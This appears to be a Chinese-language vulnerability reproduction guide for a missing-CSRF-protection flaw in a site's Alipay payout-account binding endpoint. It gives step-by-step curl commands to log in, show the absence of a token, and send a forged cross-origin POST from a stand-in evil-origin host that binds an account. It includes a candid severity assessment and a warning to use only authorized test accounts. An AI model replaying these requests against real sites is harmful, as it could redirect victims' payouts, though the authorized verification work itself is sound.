# /mobile/zfb/bind 支付宝收款账户绑定：零 CSRF 令牌 + 不校验 Origin/Referer + type 槽位客户端可控

## 0. 前置
- 一个仍可登录的普通会员会话（自建即可）。登录前必须先自证会话有效，**排除 302 假阴性**：
  `GET /mobile/member/index` 返回 200 且正文含该手机号。
- 该账号尚未绑定支付宝（bind 页 `realname` / `idcard` 无 `readonly`、`mobile` 为空、按钮为「立即绑定」）。
- `python requests(trust_env=False)` 或 `curl --noproxy '*'` **直连源站**，不使用代理。

## 1. 登录并自证会话
```bash
H='https://<HOST>'
# ① 取一次性 __token__（同一 PHPSESSID）
curl -sk --noproxy '*' -c cj.txt "$H/signin" -o signin.html
TOKEN=$(grep -oE 'name="__token__" value="[^"]+' signin.html | head -1 | sed 's/.*value="//')

# ② 登录
curl -sk --noproxy '*' -b cj.txt -c cj.txt -X POST "$H/signin" \
  -H 'X-Requested-With: XMLHttpRequest' \
  --data-urlencode "mobile=<手机号>" --data-urlencode "password=<口令>" --data-urlencode "__token__=$TOKEN"
#  → {"code":200,"msg":"登陆成功","url":"/index/index"}

# ③ 会话自证（关键，别跳过）
curl -sk --noproxy '*' -b cj.txt "$H/mobile/member/index" | grep -o '<手机号>'
```

## 2. 判据 A：页面里根本没有 CSRF 令牌
```bash
curl -sk --noproxy '*' -b cj.txt "$H/mobile/zfb/bind" -o bind.html
grep -c '__token__' bind.html    # 期望 0
grep -c 'csrf'      bind.html    # 期望 0
grep -o '<form[^>]*>' bind.html   # 形如 <form class="layui-form" >：无 action、无隐藏域
```
内联提交是 `$.post("/mobile/zfb/bind", data.field)` —— 前端不产生任何令牌。

## 3. 判据 B：跨站来源仍被受理（服务端零来源校验）
```bash
curl -sk --noproxy '*' -b cj.txt -X POST "$H/mobile/zfb/bind" \
  -H 'Origin: https://evil-origin.example' \
  -H 'Referer: https://evil-origin.example/x.html' \
  -H 'X-Requested-With: XMLHttpRequest' \
  --data 'realname=<姓名>&idcard=<身份证>&mobile=139000013872&type=2'
#  → 200 / 89B {"code":true,"msg":"提交成功，请等待审核","url":"\/mobile\/zfb\/bind\/type\/2"}
#  与同源 Referer 提交结果同形：无 403、无 code:false
```

## 4. 判据 C：真的落库（不是"提交成功"的空话）
```bash
curl -sk --noproxy '*' -b cj.txt "$H/mobile/zfb/bind" -o after.html
grep -o '<input[^>]*name="mobile"[^>]*>' after.html
#  → value="139000013871"  readonly     ← 客户端提交的账号被写入并进入绑定态
#  → 按钮由「立即绑定」变为「绑定成功」，realname/idcard 亦变 readonly 且等于提交值
```

## 5. 槽位与越权边界
- `type` 客户端可控：同一会话 `type=1` 与 `type=2` 各提交一次均 200「提交成功」，
  但页面恒只渲染 `type=1` 槽（两次读回 md5 相同）⇒ 服务端未对槽位做白名单。**只算槽位未校验，不算越权写。**
- `uid` 不被采信：同请求附 `uid=999999999`（users 表不存在）时，记录仍落在**当前会话账号**下，
  页面不出现该 uid ⇒ **不构成跨用户 mass assignment**，不要报 IDOR。

## 6. 危害上限（必须如实写，别直接报 high）
`token` Cookie 为 `Path=/` 且无 SameSite，`PHPSESSID` 亦无 SameSite。
Chrome 默认把无 SameSite 视为 `Lax`，**跨站 POST 不随带 Cookie** ⇒ 纯浏览器一键 CSRF 在默认 Lax 下不自动成立。
但「服务端零来源校验、零令牌校验」是直接观测到的防护缺失，对以下通道成立：
- 同站子域（同站判定下 Lax 仍带 Cookie）；
- 旧客户端 / 非浏览器自动化通道（可自携 Cookie）；
- 与本站其它写端点（如 `addaddress` 实测同样接受 `evil-origin`）构成同一族 CSRF 面。
若站点将来把 Cookie 改为 `SameSite=None` 或引入 Cookie 会话，则本条立即升级为可一键改绑收款账户。

## 7. 副作用与善后
该绑定**无解绑入口**（`/mobile/zfb/del` 参数未知，一律 500/6651B），写入后无法自行回滚。
**验证前必须先确认是自建/授权账号**，且写入的必须是明显测试值（如 `13900001387x`），不要用真实他人账户。

## 8. 失败常见原因
1. 跳过了"会话自证"一步，实际是 302 到登录页，却把登录页 200 当成"写成功"。
2. 用了代理 → 会话错乱/响应被改写。
3. 每发都重新 GET 但不带 cookie jar → `__token__` 与 PHPSESSID 不配对，登录失败。
4. 目标已加固：带 `evil-origin` 返回 `code:false` 或 403，或读回页 `mobile` 仍空、按钮仍「立即绑定」⇒ 本条不成立。
5. 账号已绑定过 → 页面是 readonly 状态，写不进新值，需换未绑定账号。